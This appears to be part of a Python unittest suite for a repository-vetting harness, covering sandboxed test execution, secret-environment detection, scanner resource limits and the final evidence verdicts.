            self.assertIn("Ran 1 test", completed.stderr)

    def test_commands_declare_sandbox_root_as_cwd(self):
        inventory = [
            {"path": "test_beta.py", "symlink": False},
            {"path": "tests/test_alpha.py", "symlink": False},
        ]
        root = Path("/sandbox/repo")
        commands = adapters.build_test_commands(inventory, root)
        self.assertEqual(len(commands), 2)
        for command in commands:
            self.assertEqual(command["cwd"], str(root))

    def test_command_runs_from_sandbox_root_and_imports_root_module(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = write_tree(
                Path(tmp) / "repo",
                {
                    "main.py": "def best_move():\n    return 1\n",
                    "tests/test_game.py": (
                        "import unittest\n"
                        "from main import best_move\n"
                        "\n"
                        "class T(unittest.TestCase):\n"
                        "    def test_move(self):\n"
                        "        self.assertEqual(best_move(), 1)\n"
                    ),
                },
            )
            commands = adapters.build_test_commands(
                [{"path": "tests/test_game.py", "symlink": False}], root
            )
            self.assertEqual(len(commands), 1)
            self.assertEqual(commands[0]["cwd"], str(root))
            completed = subprocess.run(
                commands[0]["argv"],
                capture_output=True,
                text=True,
                cwd=commands[0]["cwd"],
                timeout=60,
            )
            self.assertEqual(completed.returncode, 0, msg=completed.stderr)
            self.assertIn("Ran 1 test", completed.stderr)
            self.assertIn("OK", completed.stderr)

    def test_command_list_is_capped(self):
        inventory = [
            {"path": f"tests/test_case_{index:03d}.py", "symlink": False}
            for index in range(80)
        ]
        commands = adapters.build_test_commands(inventory, Path("/sandbox/repo"))
        self.assertEqual(len(commands), adapters.MAX_TEST_COMMANDS)


class FakeSandbox:
    def __init__(
        self, root, exit_codes=None, env=None, timed_out=False, limit_outcomes=None
    ):
        self.root = Path(root)
        self.work = self.root.parent / "work"
        self.exit_codes = list(exit_codes or [])
        self.custom_env = env
        self.timed_out = timed_out
        self.limit_outcomes = limit_outcomes
        self.calls = []

    def env(self):
        return self.custom_env if self.custom_env is not None else minimal_env(self.work)

    def run(self, argv, timeout=30, cwd=None):
        self.calls.append((list(argv), timeout, cwd))
        extra = {}
        if self.limit_outcomes is not None:
            extra["limit_outcomes"] = dict(self.limit_outcomes)
        if self.timed_out:
            return CommandResult(
                argv=list(argv),
                exit_code=None,
                stdout="",
                stderr="",
                timed_out=True,
                **extra,
            )
        code = self.exit_codes.pop(0) if self.exit_codes else 0
        return CommandResult(
            argv=list(argv),
            exit_code=code,
            stdout="ok\n",
            stderr="",
            timed_out=False,
            **extra,
        )


class TestRunTestsAdapter(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.workdir = self.base / "workdir"
        self.workdir.mkdir()
        self.sandbox_root = self.base / "scratch" / "repo"
        (self.sandbox_root / "tests").mkdir(parents=True)

    def _ctx(self, sandbox, inventory=None):
        inventory = inventory or [
            {"path": "install.sh", "symlink": False},
            {"path": "tests/test_alpha.py", "symlink": False},
            {"path": "src/app.py", "symlink": False},
        ]
        return make_ctx(
            self.workdir,
            evidence={
                "inspect": {"inventory": inventory},
                "build_sandbox": {"sandbox": sandbox},
            },
        )

    def test_runs_only_allowlisted_commands_and_passes(self):
        sandbox = FakeSandbox(self.sandbox_root, exit_codes=[0])
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertTrue(result.passed)
        self.assertEqual(result.number, 8)
        self.assertEqual(result.name, "run tests")
        self.assertEqual(result.condition, "No access to secrets")
        self.assertEqual(len(sandbox.calls), 1)
        argv, timeout, cwd = sandbox.calls[0]
        self.assertEqual(cwd, str(self.sandbox_root))
        self.assertEqual(
            argv,
            [
                sys.executable,
                "-m",
                "unittest",
                "discover",
                "-s",
                str(self.sandbox_root / "tests"),
                "-p",
                "test_alpha.py",
            ],
        )
        self.assertEqual(timeout, adapters.TEST_TIMEOUT_SECONDS)
        self.assertEqual(len(result.evidence["results"]), 1)
        self.assertEqual(result.evidence["results"][0]["exit_code"], 0)
        self.assertIs(result.evidence["no_secrets"], True)
        self.assertTrue(result.evidence["passed_tests"])
        self.assertNotIn("install.sh", " ".join(argv))

    def test_fails_when_a_test_command_fails(self):
        sandbox = FakeSandbox(self.sandbox_root, exit_codes=[1])
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "No access to secrets")
        self.assertFalse(result.evidence["passed_tests"])
        self.assertEqual(result.evidence["results"][0]["exit_code"], 1)

    def test_fails_when_a_test_command_times_out(self):
        sandbox = FakeSandbox(self.sandbox_root, timed_out=True)
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertTrue(result.evidence["results"][0]["timed_out"])
        self.assertIsNone(result.evidence["results"][0]["exit_code"])

    def test_fails_when_environment_exposes_secret_like_keys(self):
        env = minimal_env(self.base / "work")
        env["GITHUB_TOKEN"] = "ghp_leak"
        sandbox = FakeSandbox(self.sandbox_root, exit_codes=[0], env=env)
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertIs(result.evidence["no_secrets"], False)
        self.assertIn("GITHUB_TOKEN", result.evidence["secret_env_keys"])
        self.assertNotIn("ghp_leak", json.dumps(result.evidence))
        self.assertEqual(sandbox.calls, [])

    def test_fails_when_sandbox_was_not_built(self):
        ctx = make_ctx(
            self.workdir,
            evidence={"inspect": {"inventory": []}, "build_sandbox": {}},
        )
        result = adapters.adapter_run_tests(ctx)
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "No access to secrets")
        self.assertIn("error", result.evidence)

    def test_no_tests_is_explicitly_not_applicable_and_completes_phase(self):
        # S5 (parent decision): the audit accepts that some repositories
        # have no tests, so the phase completes; but the evidence must keep
        # the explicit NOT APPLICABLE marker, must not claim test
        # verification (passed_tests stays null, no error), and must stay
        # distinguishable from NOT EXECUTED and failed.
        sandbox = FakeSandbox(self.sandbox_root)
        result = adapters.adapter_run_tests(
            self._ctx(sandbox, inventory=[{"path": "src/app.py", "symlink": False}])
        )
        self.assertTrue(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "NOT APPLICABLE")
        self.assertIsNone(result.evidence["passed_tests"])
        self.assertNotIn("error", result.evidence)
        self.assertEqual(result.evidence["commands"], [])
        self.assertEqual(result.evidence["results"], [])
        self.assertEqual(sandbox.calls, [])

    def test_passing_tests_record_passed_outcome(self):
        # PRESERVE: executed-and-passed stays a success, now with the
        # explicit outcome field.
        sandbox = FakeSandbox(self.sandbox_root, exit_codes=[0])
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertTrue(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "passed")
        self.assertIs(result.evidence["passed_tests"], True)

    def test_failing_tests_record_failed_outcome(self):
        # PRESERVE: a failing test command still fails the phase with the
        # same error text, now classified as "failed" (executed, not passed).
        sandbox = FakeSandbox(self.sandbox_root, exit_codes=[1])
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "failed")
        self.assertIs(result.evidence["passed_tests"], False)
        self.assertEqual(
            result.evidence["error"],
            "one or more allowlisted test commands failed",
        )

    def test_timeout_records_not_executed_outcome(self):
        sandbox = FakeSandbox(self.sandbox_root, timed_out=True)
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "NOT EXECUTED")
        self.assertIs(result.evidence["passed_tests"], False)

    def test_sandbox_error_records_not_executed_outcome(self):
        class ErroringSandbox(FakeSandbox):
            def run(self, argv, timeout=30, cwd=None):
                self.calls.append((list(argv), timeout, cwd))
                raise RuntimeError("sandbox refused")

        sandbox = ErroringSandbox(self.sandbox_root, exit_codes=[0])
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "NOT EXECUTED")
        self.assertIs(result.evidence["passed_tests"], False)
        self.assertTrue(result.evidence["results"][0]["error"])

    def test_missing_sandbox_records_not_executed_outcome(self):
        ctx = make_ctx(
            self.workdir,
            evidence={"inspect": {"inventory": []}, "build_sandbox": {}},
        )
        result = adapters.adapter_run_tests(ctx)
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "NOT EXECUTED")
        self.assertIn("error", result.evidence)

    def test_env_read_failure_records_not_executed_outcome(self):
        class BadEnvSandbox(FakeSandbox):
            def env(self):
                raise RuntimeError("env unreadable")

        sandbox = BadEnvSandbox(self.sandbox_root)
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "NOT EXECUTED")
        self.assertIn("error", result.evidence)

    def test_secret_env_records_not_executed_outcome(self):
        env = minimal_env(self.base / "work")
        env["GITHUB_TOKEN"] = "ghp_leak"
        sandbox = FakeSandbox(self.sandbox_root, exit_codes=[0], env=env)
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["test_outcome"], "NOT EXECUTED")
        self.assertIs(result.evidence["no_secrets"], False)

    def test_records_unapplied_limit_outcomes_as_not_applied(self):
        outcomes = {
            "cpu": {"applied": True, "value": 30, "status": "applied"},
            "address_space": {
                "applied": False,
                "value": 4294967296,
                "error": "ValueError: current limit exceeds maximum limit",
                "status": "NOT applied",
            },
        }
        sandbox = FakeSandbox(
            self.sandbox_root, exit_codes=[0], limit_outcomes=outcomes
        )
        result = adapters.adapter_run_tests(self._ctx(sandbox))
        self.assertTrue(result.passed)
        recorded = result.evidence["results"][0]["limit_outcomes"]
        self.assertEqual(recorded, outcomes)
        self.assertIs(
            result.evidence["limit_outcomes"]["address_space"]["applied"], False
        )
        self.assertEqual(
            result.evidence["limit_outcomes"]["address_space"]["status"],
            "NOT applied",
        )
        self.assertIn("NOT applied", json.dumps(result.evidence))


class TestVerifyOutputsAdapter(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.tarball = self.base / "tarball.tar.gz"
        self.tarball.write_bytes(b"tarball-bytes")
        self.sha = hashlib.sha256(b"tarball-bytes").hexdigest()

    def _evidence(self):
        return {
            "phase_conditions": [
                {
                    "number": spec.number,
                    "name": spec.name,
                    "condition": spec.condition_to_advance,
                    "passed": True,
                }
                for spec in PHASES[:8]
            ],
            "download": {
                "commit": COMMIT,
                "tarball_sha256": self.sha,
                "tarball_path": str(self.tarball),
                "root": str(self.base / "repo"),
            },
            "inspect": {"no_execution": True, "file_count": 2, "inventory": []},
            "scan": {
                "analysis_completed": True,
                "scanners": [
                    {
                        "name": "semgrep",
                        "available": True,
                        "ok": True,
                        "findings": 0,
                        "summary": "clean",
                    }
                ],
                "gate": {"allow": True, "reasons": ["clean"]},
            },
            "dependency_review": {
                "manifests": ["requirements.txt"],
                "declared": [],
                "risks": [],
                "blocking": [],
                "assessed": True,
            },
            "build_sandbox": {"unprivileged": True, "network": "denied"},
            "run_tests": {
                "commands": [{"argv": [sys.executable, "-m", "unittest"]}],
                "results": [
                    {
                        "argv": [sys.executable, "-m", "unittest"],
                        "exit_code": 0,
                        "timed_out": False,
                    }
                ],
                "no_secrets": True,
                "passed_tests": True,
                "test_outcome": "passed",
            },
        }

    def _run(self, evidence=None):
        ctx = make_ctx(self.base, evidence=evidence or self._evidence())
        return adapters.adapter_verify_outputs(ctx)

    def _failed_checks(self, result):
        return {
            check["name"] for check in result.evidence["checks"] if not check["ok"]
        }

    def test_verifies_full_evidence_and_returns_final_verdict(self):
        result = self._run()
        self.assertTrue(result.passed)
        self.assertEqual(result.number, 9)
        self.assertEqual(result.name, "verify results")
        self.assertEqual(result.condition, "Evidence verified")
        self.assertEqual(result.evidence["verdict"], "Evidence verified")
        self.assertIs(result.evidence["ok"], True)
        self.assertEqual(result.evidence["checks_failed"], [])
        self.assertEqual(len(result.evidence["conditions"]), 9)
        self.assertEqual(
            [c["condition"] for c in result.evidence["conditions"]],
            [spec.condition_to_advance for spec in PHASES],
        )
        json.dumps(result.evidence)

    def test_denies_when_gate_denied(self):
        evidence = self._evidence()
        evidence["scan"]["gate"] = {"allow": False, "reasons": ["secret"]}
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertEqual(result.condition, "Evidence verified")
        self.assertEqual(result.evidence["verdict"], "Evidence not verified")
        self.assertIn("gate_decision", self._failed_checks(result))

    def test_denies_when_tarball_was_tampered(self):
        evidence = self._evidence()
        self.tarball.write_bytes(b"tampered")
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertIn("tarball_integrity", self._failed_checks(result))

    def test_denies_when_phase_conditions_are_incomplete(self):
        evidence = self._evidence()
        evidence["phase_conditions"] = evidence["phase_conditions"][:-1]
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertIn("phase_conditions", self._failed_checks(result))

    def test_denies_when_tests_failed(self):
        evidence = self._evidence()
        evidence["run_tests"]["results"][0]["exit_code"] = 1
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertIn("tests", self._failed_checks(result))

    def test_denies_when_tests_not_applicable(self):
        # S5 (parent decision): phase 8 completes a repository without
        # tests with an explicit NOT APPLICABLE marker, but phase 9 must
        # never present that as a successful test execution.
        evidence = self._evidence()
        evidence["run_tests"] = {
            "commands": [],
            "results": [],
            "no_secrets": True,
            "passed_tests": None,
            "test_outcome": "NOT APPLICABLE",
        }
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertEqual(result.evidence["verdict"], "Evidence not verified")
        self.assertIn("tests", self._failed_checks(result))
        tests_check = next(
            check
            for check in result.evidence["checks"]
            if check["name"] == "tests"
        )
        self.assertIn("NOT APPLICABLE", tests_check["detail"])
        self.assertIn("not verified", tests_check["detail"])

    def test_denies_when_test_outcome_is_missing(self):
        # Fail closed: evidence without an explicit outcome cannot prove
        # tests were executed and passed, even when every recorded result
        # looks clean.
        evidence = self._evidence()
        evidence["run_tests"].pop("test_outcome", None)
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertIn("tests", self._failed_checks(result))

    def test_denies_when_dependency_risks_are_blocking(self):
        evidence = self._evidence()
        evidence["dependency_review"]["blocking"] = [{"kind": "install_script"}]
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertIn("dependency_review", self._failed_checks(result))

    def test_denies_when_commit_does_not_match_candidate(self):
        evidence = self._evidence()
        evidence["download"]["commit"] = "c" * 40
        result = self._run(evidence)
        self.assertFalse(result.passed)
        self.assertIn("commit_pinned", self._failed_checks(result))


class TestBuildSandboxPlatformGuard(unittest.TestCase):
    def test_fails_closed_with_platform_error_on_non_darwin(self):
        with tempfile.TemporaryDirectory() as tmp:
            src = write_tree(Path(tmp) / "repo", {"README.md": "hello\n"})
            workdir = Path(tmp) / "workdir"
            workdir.mkdir()
            ctx = make_ctx(workdir, evidence={"download": {"root": str(src)}})
            with mock.patch("harness.deterministic.sandbox.sys.platform", "linux"):
                result = adapters.adapter_build_sandbox(ctx)
            sandbox = result.evidence.get("sandbox")
            if sandbox is not None:
                self.addCleanup(sandbox.destroy)
            self.assertFalse(result.passed)
            self.assertEqual(result.number, 7)
            self.assertIs(result.evidence["unprivileged"], False)
            self.assertIn("unsupported platform", result.evidence["error"])
            self.assertIn("linux", result.evidence["error"])


class TestLimitEvidenceRendering(unittest.TestCase):
    def _report(self, limit_outcomes):
        run_tests = {
            "commands": [],
            "results": [
                {
                    "argv": [],
                    "path": "tests/test_x.py",
                    "exit_code": 0,
                    "timed_out": False,
                    "stdout": "",
                    "stderr": "",
                }
            ],
            "env_keys": [],
            "no_secrets": True,
            "passed_tests": True,
        }
        if limit_outcomes is not None:
            run_tests["limit_outcomes"] = limit_outcomes
            run_tests["results"][0]["limit_outcomes"] = limit_outcomes
        return {
            "candidate": {"owner": "o", "repo": "r", "commit": "c" * 40},
            "passed": True,
            "phases": [],
            "evidence": {
                "build_sandbox": {
                    "unprivileged": True,
                    "uid": 501,
                    "network": "denied",
                    "writes": "scratch-only",
                    "read_only_copy": True,
                    "sandbox_exec": "/usr/bin/sandbox-exec",
                    "sandbox_exec_available": True,
                    "scratch": "/tmp/x",
                    "profile_path": "/tmp/x/sandbox.sb",
                    "limits": {
                        "cpu_seconds": 30,
                        "address_space_bytes": 4294967296,
                        "file_size_bytes": 67108864,
                        "wall_seconds": 30,
                    },
                },
                "run_tests": run_tests,
            },
        }

    def test_render_marks_unapplied_limit_as_not_applied(self):
        from harness.flows import evaluate_repo

        outcomes = {
            "cpu": {"applied": True, "value": 30, "status": "applied"},
            "address_space": {
                "applied": False,
                "value": 4294967296,
                "error": "ValueError: refused",
                "status": "NOT applied",
            },
        }
        text = evaluate_repo.render_evidence(
            self._report(outcomes),
            command="cmd",
            scanner_versions={},
            generated_at="2026-12-19T00:00:00Z",
        )
        self.assertIn("address_space: NOT applied", text)
        self.assertIn("cpu: applied", text)

    def test_render_does_not_claim_unobserved_limit_outcomes_as_applied(self):
        from harness.flows import evaluate_repo

        text = evaluate_repo.render_evidence(
            self._report(None),
            command="cmd",
            scanner_versions={},
            generated_at="2026-12-19T00:00:00Z",
        )
        self.assertIn("limit application outcomes: not observed", text)
        self.assertNotIn("cpu: applied", text)


@unittest.skipUnless(
    Path("/usr/bin/sandbox-exec").exists(), "macOS Seatbelt sandbox-exec unavailable"
)
class TestBuildSandboxAdapter(unittest.TestCase):
    def test_builds_unprivileged_sandbox_outside_workdir(self):
        with tempfile.TemporaryDirectory() as tmp:
            src = write_tree(Path(tmp) / "repo", {"README.md": "hello\n"})
            workdir = Path(tmp) / "workdir"
            workdir.mkdir()
            ctx = make_ctx(workdir, evidence={"download": {"root": str(src)}})
            result = adapters.adapter_build_sandbox(ctx)
            sandbox = result.evidence.get("sandbox")
            if sandbox is not None:
                self.addCleanup(sandbox.destroy)
            self.assertTrue(result.passed, msg=result.evidence)
            self.assertEqual(result.number, 7)
            self.assertEqual(result.name, "build sandbox")
            self.assertEqual(result.condition, "Unprivileged")
            self.assertIs(result.evidence["unprivileged"], True)
            self.assertEqual(result.evidence["network"], "denied")
            self.assertEqual(result.evidence["uid"], os.geteuid())
            self.assertEqual(
                set(result.evidence["limits"]),
                {"cpu_seconds", "address_space_bytes", "file_size_bytes", "wall_seconds"},
            )
            scratch = Path(result.evidence["scratch"])
            self.assertTrue(scratch.is_dir())
            self.assertNotIn(workdir.resolve(), scratch.parents)
            self.assertTrue(Path(result.evidence["profile_path"]).is_file())

    def test_fails_without_downloaded_root(self):
        with tempfile.TemporaryDirectory() as tmp:
            ctx = make_ctx(Path(tmp), evidence={})
            result = adapters.adapter_build_sandbox(ctx)
            self.assertFalse(result.passed)
            self.assertEqual(result.condition, "Unprivileged")
            self.assertIn("error", result.evidence)


class GuardedResourceImportTests(unittest.TestCase):
    """F4/R3-resource-import-portability: the Unix-only ``resource`` module is
    imported defensively. On a platform without it the module stays
    importable and the scanner limits degrade to a recorded NOT applied."""

    def test_module_stays_importable_without_resource(self):
        real_import = __import__

        def guarded_import(name, *args, **kwargs):
            if name == "resource":
                raise ImportError("simulated platform without the resource module")
            return real_import(name, *args, **kwargs)

        try:
            with mock.patch("builtins.__import__", side_effect=guarded_import):
                reloaded = importlib.reload(adapters)
                self.assertIsNone(reloaded.resource)
                # The public surface is intact after the guarded import.
                self.assertTrue(callable(reloaded.govulncheck_advisory))
                self.assertTrue(callable(reloaded.adapter_static_scan))
        finally:
            # Restore the real module state for the other tests.
            importlib.reload(adapters)

    def test_scanner_limits_degrade_to_recorded_not_applied(self):
        with mock.patch.object(adapters, "resource", None):
            outcomes = adapters._apply_scanner_limits()
        self.assertEqual(
            sorted(outcomes), ["address_space", "cpu", "file_size"]
        )
        for outcome in outcomes.values():
            self.assertFalse(outcome["applied"])
            self.assertEqual(outcome["status"], "NOT applied")
            self.assertIn("resource module", outcome["error"])


class GovulncheckLimitPolicyTests(unittest.TestCase):
    """S3 (audit H3): the govulncheck bridge persists scanner limit outcomes
    into evidence; a refused mandatory limit blocks the launch."""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.base = Path(self._tmp.name)
        self.root = write_tree(
            self.base / "repo",
            {
                "go.mod": "module example.com/x\n\ngo 1.22\n",
                "main.go": "package main\n\nfunc main() {}\n",
            },
        )
        self.binary = self.base / "bin" / "govulncheck"
        self.binary.parent.mkdir(parents=True, exist_ok=True)
        self.binary.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        self.binary.chmod(0o755)
        self.db = self.base / "vulndb"
        (self.db / "index").mkdir(parents=True)
        (self.db / "index" / "modules.json").write_text("[]\n", encoding="utf-8")

    def _runner_env(self):
        return {"PATH": os.environ.get("PATH", ""), "HOME": str(self.base)}

    def test_runner_persists_optional_limit_refusal_in_result(self):
        # A3/S5 (T11/A3-remainder): the launcher applies the limits in the
        # child's own process; an optional limit the kernel refuses (here: a
        # negative address-space value, which setrlimit rejects with its own
        # error) is recorded as NOT applied in the result and never blocks.
        with mock.patch.object(
            adapters, "SCANNER_ADDRESS_SPACE_BYTES", -1
        ):
            outcome = adapters._run_govulncheck_subprocess(
                [sys.executable, "-c", "print('x')"],
                env=self._runner_env(),
                cwd=str(self.root),
                timeout=30,
            )
        self.assertEqual(outcome.exit_code, 0)
        outcomes = outcome.limit_outcomes
        self.assertEqual(set(outcomes), {"cpu", "address_space", "file_size"})
        self.assertIs(outcomes["address_space"]["applied"], False)
        self.assertEqual(outcomes["address_space"]["status"], "NOT applied")
        self.assertIs(outcomes["cpu"]["applied"], True)
        self.assertIs(outcomes["file_size"]["applied"], True)

    def test_runner_mandatory_refusal_raises_with_evidence_attached(self):
        # A3/S5 (T11/A3-remainder): a mandatory limit the kernel refuses
        # (here: a negative CPU value, which setrlimit rejects) fails the
        # launch closed BEFORE the scanner starts: the refusal is raised as
        # an OSError carrying the limit evidence, and the scanner never runs.
        marker = self.base / "child-ran.txt"
        binary = self.base / "bin" / "govulncheck-marker"
        binary.write_text(
            f"#!/bin/sh\ntouch '{marker}'\nexit 0\n", encoding="utf-8"
        )
        binary.chmod(0o755)
        with mock.patch.object(adapters, "SCANNER_CPU_SECONDS", -1):
            with self.assertRaises(OSError) as ctx:
                adapters._run_govulncheck_subprocess(
                    [str(binary)],
                    env=self._runner_env(),
                    cwd=str(self.root),
                    timeout=30,
                )
        # Fail closed: the scanner never ran and the refusal is evidence.
        self.assertFalse(marker.exists())
        outcomes = getattr(ctx.exception, "limit_outcomes", {})
        self.assertIs(outcomes["cpu"]["applied"], False)
        self.assertEqual(outcomes["cpu"]["status"], "NOT applied")

    def test_launch_path_has_no_preexec_fn(self):
        # T11/A3-remainder: the govulncheck bridge launch path is spawn-safe
        # — no preexec_fn anywhere; the rlaunch launcher applies the limits
        # in the child's own process before exec (same mechanism as
        # harness/gate/scanners.py and the sandbox child launch).
        import ast

        source = (
            Path(adapters.__file__).resolve()
        ).read_text(encoding="utf-8")
        tree = ast.parse(source)
        for node in ast.walk(tree):
            if isinstance(node, ast.keyword) and node.arg == "preexec_fn":
                self.fail(
                    f"adapters.py still uses preexec_fn at line {node.lineno}"
                )

    def test_runner_launches_through_the_rlaunch_launcher(self):
        # T11/A3-remainder: the default runner launches the scanner through
        # the rlaunch launcher (python -m harness.deterministic.rlaunch
        # <spec> -- <argv>), not through a preexec hook.
        captured = {}

        class FakeCompleted:
            pid = 424242
            returncode = 0

            def communicate(self, timeout=None):
                return "", ""

        def fake_popen(argv, **kwargs):
            captured["argv"] = list(argv)
            captured["kwargs"] = kwargs
            return FakeCompleted()

        with mock.patch.object(
            adapters.subprocess, "Popen", side_effect=fake_popen
        ):
            outcome = adapters._run_govulncheck_subprocess(
                [sys.executable, "-c", "print('x')"],
                env=self._runner_env(),
                cwd=str(self.root),
                timeout=30,
            )
        argv = captured["argv"]
        self.assertEqual(argv[0], sys.executable)
        self.assertEqual(argv[1], "-m")
        self.assertEqual(argv[2], "harness.deterministic.rlaunch")
        spec = json.loads(argv[3])
        self.assertEqual(argv[4], "--")
        self.assertEqual(argv[5:], [sys.executable, "-c", "print('x')"])
        self.assertEqual(
            set(spec["limits"]), {"cpu", "address_space", "file_size"}
        )
        self.assertEqual(set(spec["mandatory"]), {"cpu", "file_size"})
        self.assertTrue(spec["outcomes_path"])
        self.assertTrue(spec["status_path"])
        self.assertIn("PYTHONPATH", spec["pop_env"])
        self.assertNotIn("preexec_fn", captured["kwargs"])
        self.assertEqual(outcome.exit_code, 0)

    def test_advisory_evidence_records_not_applied_optional_limit(self):
        # A3/S5 (T11/A3-remainder): the optional-limit refusal is recorded
        # in the advisory evidence exactly as the preexec era recorded it.
        stream_file = self.base / "stream.json"
        stream_file.write_text(GOVULNCHECK_STREAM, encoding="utf-8")
        binary = self.base / "bin" / "govulncheck-stream"
        binary.write_text(f"#!/bin/sh\ncat '{stream_file}'\n", encoding="utf-8")
        binary.chmod(0o755)

        with mock.patch.object(
            adapters, "SCANNER_ADDRESS_SPACE_BYTES", -1
        ):
            result = adapters.govulncheck_advisory(
                self.root, binary=str(binary), db_dir=str(self.db)
            )
        self.assertEqual(result["status"], "advisory", result.get("reason"))
        self.assertTrue(result["executed"])
        outcomes = result["limit_outcomes"]
        self.assertIs(outcomes["address_space"]["applied"], False)
        self.assertEqual(outcomes["address_space"]["status"], "NOT applied")
        self.assertIs(outcomes["cpu"]["applied"], True)
        self.assertIs(outcomes["file_size"]["applied"], True)


class SharedIdentityGateContractTests(unittest.TestCase):
    """S3/R3-S2: the root-degradation evidence string is user-visible text
    shared by the gate scanners and the deterministic adapters. Both modules
    must consume the single neutral contract (harness.evidence_contract) so
    the mirrored strings cannot drift silently."""

    def test_both_modules_consume_the_shared_contract(self):
        from harness import evidence_contract
        from harness.gate import scanners

        self.assertIs(
            scanners.ROOT_IDENTITY_GATE_DEGRADATION,
            evidence_contract.ROOT_IDENTITY_GATE_DEGRADATION,
        )
        self.assertIs(
            adapters.ROOT_IDENTITY_GATE_DEGRADATION,
            evidence_contract.ROOT_IDENTITY_GATE_DEGRADATION,
        )
        self.assertIs(
            scanners._identity_gate_degradations,
            evidence_contract.identity_gate_degradations,
        )
        self.assertIs(
            adapters._identity_gate_degradations,
            evidence_contract.identity_gate_degradations,
        )
        self.assertEqual(
            scanners.ROOT_IDENTITY_GATE_DEGRADATION,
            adapters.ROOT_IDENTITY_GATE_DEGRADATION,
        )


if __name__ == "__main__":
    unittest.main()
